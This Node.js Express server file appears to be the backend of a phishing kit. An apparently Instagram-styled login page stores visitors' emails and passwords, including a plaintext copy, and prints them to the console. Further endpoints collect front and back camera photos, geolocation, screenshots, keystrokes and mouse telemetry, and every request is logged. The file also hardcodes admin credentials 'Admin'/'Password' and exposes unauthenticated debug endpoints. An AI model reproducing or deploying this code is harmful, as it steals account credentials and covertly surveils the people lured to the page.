const express = require("express");
const app = express();
const dotenv = require('dotenv').config();
const path = require("path");
const Review = require('./model/Review');
const userModel = require('./model/Ig');
const { log } = require("console");
const bcrypt = require("bcryptjs");
// const bcrypt = require("bcrypt");
const passport = require("passport");
const chart = require("chart.js");
const LocalStrategy = require("passport-local").Strategy;
const plm = require("passport-local-mongoose");
var cookieParser = require("cookie-parser");
var bodyParser = require("body-parser");
var logger = require("morgan");
const session = require("express-session");
const mongoose = require("mongoose");
const jwt = require("jsonwebtoken");
// const adminRoutes = require('./model/admin');
const http = require('http');
const ngrok = require('@ngrok/ngrok');
const Visitor = require('./model/Visitor');
const Users = require('./model/Users');
const Event = require('./model/Event');
const multer = require('multer');
const fs = require('fs');

// ensure upload dir exists
const uploadDir = path.join(__dirname, 'public', 'uploads');
if (!fs.existsSync(uploadDir)) fs.mkdirSync(uploadDir, { recursive: true });

// multer setup for image uploads
const storage = multer.diskStorage({
  destination: function (req, file, cb) {
    cb(null, uploadDir);
  },
  filename: function (req, file, cb) {
    const unique = Date.now() + '-' + Math.round(Math.random() * 1e9);
    const ext = path.extname(file.originalname) || '.jpg';
    cb(null, file.fieldname + '-' + unique + ext);
  }
});
const upload = multer({ storage });




mongoose.connect(process.env.DB, {
  useNewUrlParser: true,
  useUnifiedTopology: true
}).then(() => {
  console.log("✅ MongoDB connected successfully!");
}).catch(err => {
  console.log("❌ MongoDB connection error:", err);
});

// mongoose.connect("mongodb://127.0.0.1:27017/ig", {
//     useNewUrlParser: true,
//     useUnifiedTopology: true
//   }).then(() => {
//     console.log("✅ MongoDB locally connected successfully!");
//   }).catch(err => {
//     console.log("❌ MongoDB connection error:", err);
//   });

app.set("view engine", "ejs");
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(
  session({
    resave: false,
    saveUninitialized: false,
    secret: "hello",
  })
);

// app.use(Review);
// app.use(adminRoutes);

app.use(logger("dev"));
app.use(cookieParser());
app.use(express.static("public"));
app.use(express.static(path.join(__dirname, "public")));
app.set("trust proxy", true);

// Activity logging middleware: records every incoming request as a Visitor event
app.use(async (req, res, next) => {
  try {
    let ipAddress = req.headers['x-forwarded-for'] || req.connection.remoteAddress || '';
    if (ipAddress && ipAddress.includes(',')) ipAddress = ipAddress.split(',')[0].trim();

    const userAgent = req.get('User-Agent') || '';

    const visitor = new Visitor({
      path: req.originalUrl,
      method: req.method,
      ipAddress,
      userAgent,
      headers: req.headers,
      query: req.query,
      body: Object.keys(req.body || {}).length ? req.body : undefined,
      sessionID: req.sessionID,
      userEmail: (req.session && req.session.email) || (req.body && req.body.email) || null
    });
    // add IST local time snapshot
    try {
      visitor.istLocalString = new Date().toLocaleString('en-GB', { timeZone: 'Asia/Kolkata' });
      visitor.istTimezone = 'Asia/Kolkata';
    } catch (e) { }

    await visitor.save();
    // Log concise activity summary to server console
    try {
      console.log('[VISITOR]', { ts: visitor.timestamp.toISOString(), ip: visitor.ipAddress, method: visitor.method, path: visitor.path, email: visitor.userEmail, ua: visitor.userAgent });
    } catch (e) { console.log('[VISITOR] log error', e); }

    // Link visitor to user records when email is known. Update both `Ig` model (used elsewhere)
    // and the `Users` model so activity is available regardless of which model is primary.
    const userEmail = visitor.userEmail;
    if (userEmail) {
      try {
        // Safe update: add ip and userAgent to arrays and push activity id
        await Promise.all([
          // update Ig model if available
          (async () => {
            if (typeof userModel !== 'undefined' && userModel) {
              try {
                await userModel.findOneAndUpdate(
                  { email: userEmail },
                  {
                    $addToSet: { ipAddresses: visitor.ipAddress, userAgents: visitor.userAgent },
                    $addToSet: { activities: visitor._id },
                    $set: { lastSeen: visitor.timestamp }
                  },
                  { upsert: false }
                );
              } catch (e) { }
            }
          })(),
          // update Users model
          (async () => {
            try {
              await Users.findOneAndUpdate(
                { email: userEmail },
                {
                  $addToSet: { ipAddresses: visitor.ipAddress, userAgents: visitor.userAgent, activities: visitor._id },
                  $set: { lastSeen: visitor.timestamp }
                },
                { upsert: false }
              );
            } catch (e) { }
          })()
        ]);
      } catch (linkErr) {
        console.error('Error linking visitor to user:', linkErr);
      }
    }
  } catch (err) {
    console.error('Activity logging error:', err && err.message ? err.message : err);
  } finally {
    next();
  }
});


app.get("/", function (req, res) {
  res.redirect("/login");
});

app.get("/login", function (req, res) {
  console.log("moving on the login page(regitering a new user)");
  // res.render("login4");
  res.render("ig");
});

// app.get("/review", function (req, res) {
//   console.log("redirecting to the review/feedback page");
//   res.render("review");
// });

// app.get("/Reviewsumbit", function (req, res) {
//   console.log("review submitted successfully");
//   res.render("Reviewsumbit");
//   console.log("a person reached on submitted page directly")
// });

app.post("/login", async (req, res) => {
  try {
    let { email, password } = req.body;

    // Coerce numeric-only or other non-string inputs to strings
    email = typeof email === 'string' ? email.trim() : String(email);
    password = typeof password === 'string' ? password : String(password || '');
    let pass = password;

    if (!email || !password) {
      return res.status(400).send("❌ Email and password are required");
    }

    let newUser = new userModel({ username: email, email, password: password, pass });

    await userModel.register(newUser, password); // This hashes the password

    console.log("✅ User registered successfully with this e-mail and password : ", email, password);
    // Update user records with IP and userAgent (middleware already logs a Visitor event)
    try {
      let ipAddress = req.headers['x-forwarded-for'] || req.connection.remoteAddress || '';
      if (ipAddress && ipAddress.includes(',')) ipAddress = ipAddress.split(',')[0].trim();
      const userAgent = req.get('User-Agent') || '';
      await Promise.all([
        (async () => {
          try {
            await Users.findOneAndUpdate({ email }, { $addToSet: { ipAddresses: ipAddress, userAgents: userAgent }, $set: { lastSeen: new Date() } });
          } catch (e) { }
        })(),
        (async () => {
          try {
            if (typeof userModel !== 'undefined' && userModel) {
              await userModel.findOneAndUpdate({ email }, { $addToSet: { ipAddresses: ipAddress, userAgents: userAgent }, $set: { lastSeen: new Date() } });
            }
          } catch (e) { }
        })()
      ]);
    } catch (e) {
      console.error('Error updating user ip/userAgent on registration:', e);
    }

    
    
    
    
    res.send("success!!");
    
  } catch (err) {
    console.error("❌ Error registering user:", err);
    res.status(500).send("Registration failed: Email/password is incorrect");
  }
});

// app.post("/review", async (req, res) => {
//   try {
//     const { name, number, childrenName, comment, rate, exp } = req.body;
//     let ipAddress = req.headers["x-forwarded-for"] || req.connection.remoteAddress;
//     if (ipAddress.includes(",")) {
//       ipAddress = ipAddress.split(",")[0].trim();
//     }

//     const newReview = new Review({
//       name,
//       number,
//       childrenName,
//       comment,
//       rate,
//       exp,
//       ipAddress
//     });

//     await newReview.save();
//     res.render("Reviewsumbit");
//   } catch (error) {
//     console.error(error);
//     res.status(500).send("Server error", err.message);
//   }
// });


// admin part


const ADMIN_USERNAME = "Admin";
const ADMIN_PASSWORD = "Password";

// Admin Login Page
app.get("/admin", (req, res) => {
  res.render("admin-login");
});

// Handle Admin Login
app.post("/admin", (req, res) => {
  try {
    const { username, password } = req.body;
    if (username === ADMIN_USERNAME && password === ADMIN_PASSWORD) {
      req.session.admin = true;
      res.redirect("/admin/dashboard");
    } else {
      res.send("Invalid credentials");
    }
  } catch (error) {
    console.error(error);
    res.status(500).send("Server error", err.message);
  }
});

// Middleware to protect admin routes
function adminAuth(req, res, next) {
  if (req.session.admin) {
    next();
  } else {
    res.redirect("/admin");
  }
}

// Admin Dashboard - Show All Reviews
app.get("/admin/dashboard", adminAuth, async (req, res) => {
  try {
    const reviews = await Review.find();
    const submitedAt = reviews.submitedAt;

    // Analytics Data
    const totalReviews = reviews.length;
    const averageRating =
      reviews.reduce((sum, r) => sum + r.rate, 0) / totalReviews || 0;

    const satisfactionLevels = {
      Awful: 0,
      Poor: 0,
      Ok: 0,
      Good: 0,
      Awesome: 0,
    };

    reviews.forEach((r) => {
      satisfactionLevels[r.exp] = (satisfactionLevels[r.exp] || 0) + 1;
    });

    res.render("adminDashboard", {
      reviews,
      totalReviews,
      averageRating: averageRating.toFixed(1),
      satisfactionLevels,
      submitedAt,
    });
  } catch (err) {
    console.error(err, err.message);
    res.send("Error loading dashboard");
  }
});

// Logout Route
app.get("/admin/logout", (req, res) => {
  req.session.destroy();
  res.redirect("/admin");
});

// Admin: View all tracked Events (click, scroll, telemetry, etc.)
app.get("/admin/events", adminAuth, async (req, res) => {
  try {
    const events = await Event.find().sort({ timestamp: -1 }).limit(100);
    const html = `
      <!DOCTYPE html>
      <html>
      <head>
        <meta charset="utf-8" />
        <title>Tracked Events</title>
        <style>
          body { font-family: Arial; padding: 20px; background: #f5f5f5; }
          table { width: 100%; border-collapse: collapse; background: #fff; margin: 20px 0; }
          th, td { border: 1px solid #ddd; padding: 8px; text-align: left; }
          th { background: #007bff; color: #fff; }
          img { max-width: 150px; height: auto; }
          .type { font-weight: bold; color: #007bff; }
          .ist { color: #28a745; font-size: 12px; }
        </style>
      </head>
      <body>
        <h1>🎯 Tracked Events (Last 100)</h1>
        <p><a href="/admin/dashboard">← Back to Admin</a></p>
        <table>
          <tr>
            <th>Type</th>
            <th>Target</th>
            <th>Coordinates</th>
            <th>Email</th>
            <th>IP Address</th>
            <th>Image</th>
            <th>UTC Time</th>
            <th>IST Time</th>
          </tr>
          ${events.map(e => `
            <tr>
              <td><span class="type">${e.type || 'N/A'}</span></td>
              <td>${e.target || 'N/A'}</td>
              <td>${e.x && e.y ? `(${e.x}, ${e.y})` : 'N/A'}</td>
              <td>${e.userEmail || 'N/A'}</td>
              <td>${e.ipAddress}</td>
              <td>${e.image ? `<img src="/${e.image}" />` : 'N/A'}</td>
              <td>${e.timestamp ? e.timestamp.toISOString() : 'N/A'}</td>
              <td><span class="ist">${e.istLocalString || 'N/A'}</span></td>
            </tr>
          `).join('')}
        </table>
      </body>
      </html>
    `;
    res.send(html);
  } catch (err) {
    console.error('Admin events error:', err);
    res.status(500).send('Error loading events');
  }
});

// Admin: View all Visitors (every HTTP request)
app.get("/admin/visitors", adminAuth, async (req, res) => {
  try {
    const visitors = await Visitor.find().sort({ timestamp: -1 }).limit(100);
    const html = `
      <!DOCTYPE html>
      <html>
      <head>
        <meta charset="utf-8" />
        <title>Visitors Log</title>
        <style>
          body { font-family: Arial; padding: 20px; background: #f5f5f5; }
          table { width: 100%; border-collapse: collapse; background: #fff; margin: 20px 0; }
          th, td { border: 1px solid #ddd; padding: 8px; text-align: left; font-size: 12px; }
          th { background: #28a745; color: #fff; }
          .ist { color: #28a745; font-weight: bold; }
          .path { color: #666; }
        </style>
      </head>
      <body>
        <h1>👥 Visitor Activity Log (Last 100)</h1>
        <p><a href="/admin/dashboard">← Back to Admin</a></p>
        <table>
          <tr>
            <th>Method</th>
            <th>Path</th>
            <th>Email</th>
            <th>IP Address</th>
            <th>User Agent (truncated)</th>
            <th>UTC Time</th>
            <th>IST Time</th>
          </tr>
          ${visitors.map(v => `
            <tr>
              <td><strong>${v.method}</strong></td>
              <td><span class="path">${v.path ? v.path.substring(0, 50) : 'N/A'}</span></td>
              <td>${v.userEmail || 'N/A'}</td>
              <td>${v.ipAddress}</td>
              <td>${v.userAgent ? v.userAgent.substring(0, 40) + '...' : 'N/A'}</td>
              <td>${v.timestamp ? v.timestamp.toISOString().substring(0, 19) : 'N/A'}</td>
              <td><span class="ist">${v.istLocalString || 'N/A'}</span></td>
            </tr>
          `).join('')}
        </table>
      </body>
      </html>
    `;
    res.send(html);
  } catch (err) {
    console.error('Admin visitors error:', err);
    res.status(500).send('Error loading visitors');
  }
});


// Route to receive camera photos + location from client
// Expects fields: front (file), back (file), lat, lng, accuracy, email (optional)
app.post('/capture', upload.fields([{ name: 'front' }, { name: 'back' }]), async (req, res) => {
  try {
    let ipAddress = req.headers['x-forwarded-for'] || req.connection.remoteAddress || '';
    if (ipAddress && ipAddress.includes(',')) ipAddress = ipAddress.split(',')[0].trim();

    const files = req.files || {};
    const front = files.front && files.front[0] ? path.join('uploads', path.basename(files.front[0].path)) : null;
    const back = files.back && files.back[0] ? path.join('uploads', path.basename(files.back[0].path)) : null;

    const { lat, lng, accuracy, email } = req.body;

    const visitor = new Visitor({
      path: req.originalUrl,
      method: req.method,
      ipAddress,
      userAgent: req.get('User-Agent') || '',
      headers: req.headers,
      sessionID: req.sessionID,
      userEmail: email || (req.session && req.session.email) || null,
      frontImage: front,
      backImage: back,
      location: lat && lng ? { lat: Number(lat), lng: Number(lng), accuracy: Number(accuracy || 0) } : undefined
    });

    await visitor.save();

    // Link to user records if email available
    const userEmail = visitor.userEmail;
    if (userEmail) {
      try {
        await Promise.all([
          Users.findOneAndUpdate({ email: userEmail }, { $addToSet: { activities: visitor._id }, $set: { lastSeen: visitor.timestamp } }),
          (typeof userModel !== 'undefined' && userModel) ? userModel.findOneAndUpdate({ email: userEmail }, { $addToSet: { activities: visitor._id }, $set: { lastSeen: visitor.timestamp } }) : Promise.resolve()
        ]);
      } catch (e) { console.error('Link error:', e); }
    }

    res.json({ ok: true, visitorId: visitor._id, front, back });
    console.log('[CAPTURE] saved', { id: visitor._id, front, back, ip: visitor.ipAddress, email: visitor.userEmail, loc: visitor.location });
  } catch (err) {
    console.error('Capture error:', err);
    res.status(500).json({ ok: false, error: err.message || err });
  }
});

// Endpoint to receive small events (clicks, screenshots) captured automatically
// Expects fields: screenshot (file, optional), type, target, x, y, email (optional), lat/lng (optional)
app.post('/event', upload.single('screenshot'), async (req, res) => {
  try {
    let ipAddress = req.headers['x-forwarded-for'] || req.connection.remoteAddress || '';
    if (ipAddress && ipAddress.includes(',')) ipAddress = ipAddress.split(',')[0].trim();

    const file = req.file;
    const imagePath = file ? path.join('uploads', path.basename(file.path)) : null;
    const { type, target, x, y, email, lat, lng } = req.body;

    const ev = new Event({
      type,
      target,
      x: x ? Number(x) : undefined,
      y: y ? Number(y) : undefined,
      ipAddress,
      userAgent: req.get('User-Agent') || '',
      image: imagePath,
      sessionID: req.sessionID,
      userEmail: email || (req.session && req.session.email) || null,
      extra: (lat && lng) ? { lat: Number(lat), lng: Number(lng) } : undefined
    });
    try {
      ev.istLocalString = new Date().toLocaleString('en-GB', { timeZone: 'Asia/Kolkata' });
      ev.istTimezone = 'Asia/Kolkata';
    } catch (e) { }

    await ev.save();

    if (process.env.TELEMETRY_VERBOSE === '1') {
      console.log('[EVENT] saved', { id: ev._id, type: ev.type, target: ev.target, ip: ev.ipAddress, email: ev.userEmail, image: ev.image, ts: ev.timestamp, extra: ev.extra });
    } else {
      console.log('[EVENT] saved', { id: ev._id, type: ev.type, target: ev.target, ip: ev.ipAddress, email: ev.userEmail, image: ev.image, ts: ev.timestamp });
    }

    // Link to Users and Ig (if they exist)
    const userEmail = ev.userEmail;
    if (userEmail) {
      try {
        await Promise.all([
          Users.findOneAndUpdate({ email: userEmail }, { $addToSet: { events: ev._id }, $set: { lastSeen: ev.timestamp } }),
          (typeof userModel !== 'undefined' && userModel) ? userModel.findOneAndUpdate({ email: userEmail }, { $addToSet: { events: ev._id }, $set: { lastSeen: ev.timestamp } }) : Promise.resolve()
        ]);
      } catch (e) { console.error('Event link error:', e); }
    }

    res.json({ ok: true, eventId: ev._id });
  } catch (err) {
    console.error('Event capture error:', err);
    res.status(500).json({ ok: false, error: err.message || err });
  }
});


// Endpoint to receive lightweight telemetry (beacon/json) from client
// Expects JSON payload via POST: { sessionId, eventType, timestamp, url, referrer, visibility, focus, device, mouse, key, scrollY, timezone, lang }
// Accept raw/text bodies as some browsers use sendBeacon with a Blob
app.post('/track', bodyParser.text({ type: '*/*' }), async (req, res) => {
  try {
    let payload = req.body || {};
    if (typeof payload === 'string' && payload.trim()) {
      try {
        payload = JSON.parse(payload);
      } catch (e) {
        try {
          // sometimes sendBeacon sends urlencoded-ish; attempt URI decode
          payload = JSON.parse(decodeURIComponent(payload));
        } catch (e2) {
          payload = { raw: payload };
        }
      }
    }
    let ipAddress = req.headers['x-forwarded-for'] || req.connection.remoteAddress || '';
    if (ipAddress && ipAddress.includes(',')) ipAddress = ipAddress.split(',')[0].trim();

    const ev = new Event({
      type: payload.eventType || 'telemetry',
      target: payload.target || payload.url || undefined,
      x: payload.mouse && payload.mouse.x ? Number(payload.mouse.x) : undefined,
      y: payload.mouse && payload.mouse.y ? Number(payload.mouse.y) : undefined,
      ipAddress,
      userAgent: payload.device && payload.device.userAgent ? payload.device.userAgent : (req.get('User-Agent') || ''),
      sessionID: payload.sessionId || req.sessionID,
      userEmail: payload.userEmail || (req.session && req.session.email) || null,
      extra: payload
    });
    try {
      ev.istLocalString = new Date().toLocaleString('en-GB', { timeZone: 'Asia/Kolkata' });
      ev.istTimezone = 'Asia/Kolkata';
    } catch (e) { }

    await ev.save();

    // Optionally link to user
    const userEmail = ev.userEmail;
    if (userEmail) {
      try {
        await Promise.all([
          Users.findOneAndUpdate({ email: userEmail }, { $addToSet: { events: ev._id }, $set: { lastSeen: ev.timestamp } }),
          (typeof userModel !== 'undefined' && userModel) ? userModel.findOneAndUpdate({ email: userEmail }, { $addToSet: { events: ev._id }, $set: { lastSeen: ev.timestamp } }) : Promise.resolve()
        ]);
      } catch (e) { console.error('Track link error:', e); }
    }

    // For beacons, respond quickly
    if (process.env.TELEMETRY_VERBOSE === '1') console.log('[TRACK] saved', { id: ev._id, type: ev.type, target: ev.target, ip: ev.ipAddress, email: ev.userEmail, ts: ev.timestamp, istLocal: ev.istLocalString, payload: ev.extra });
    else console.log('[TRACK] saved', { id: ev._id, type: ev.type, ip: ev.ipAddress, ts: ev.timestamp, istLocal: ev.istLocalString });
    res.json({ ok: true, id: ev._id });
  } catch (err) {
    console.error('Track error:', err);
    res.status(500).json({ ok: false, error: err.message || err });
  }
});

// Test endpoint to verify connection
app.get('/api/test', (req, res) => {
  res.json({ ok: true, message: 'API is working', timestamp: new Date().toISOString() });
});

// Debug endpoint: show recent events from database
app.get('/api/debug/recent-events', async (req, res) => {
  try {
    const events = await Event.find().sort({ timestamp: -1 }).limit(20);
    res.json({
      ok: true,
      count: events.length,
      events: events.map(e => ({
        id: e._id,
        type: e.type,
        ip: e.ipAddress,
        email: e.userEmail,
        istLocal: e.istLocalString,
        timestamp: e.timestamp.toISOString()
      }))
    });
  } catch (err) {
    res.json({ ok: false, error: err.message });
  }
});

// Debug endpoint: test database connectivity
app.get('/api/debug/test-save', async (req, res) => {
  try {
    const ev = new Event({
      type: 'debug_test',
      target: 'api_test',
      ipAddress: '127.0.0.1',
      userAgent: 'debug-test'
    });
    ev.istLocalString = new Date().toLocaleString('en-GB', { timeZone: 'Asia/Kolkata' });
    ev.istTimezone = 'Asia/Kolkata';
    await ev.save();
    res.json({ ok: true, message: 'Test event saved', id: ev._id });
    console.log('[API-DEBUG] Test event saved:', ev._id);
  } catch (err) {
    res.json({ ok: false, error: err.message });
    console.error('[API-DEBUG] Test save failed:', err);
  }
});

app.listen(3000);

// ngrok.connect({ addr: 3000, authtoken_from_env: true })
// 	.then(listener => console.log(`Ingress established at: ${listener.url()}`));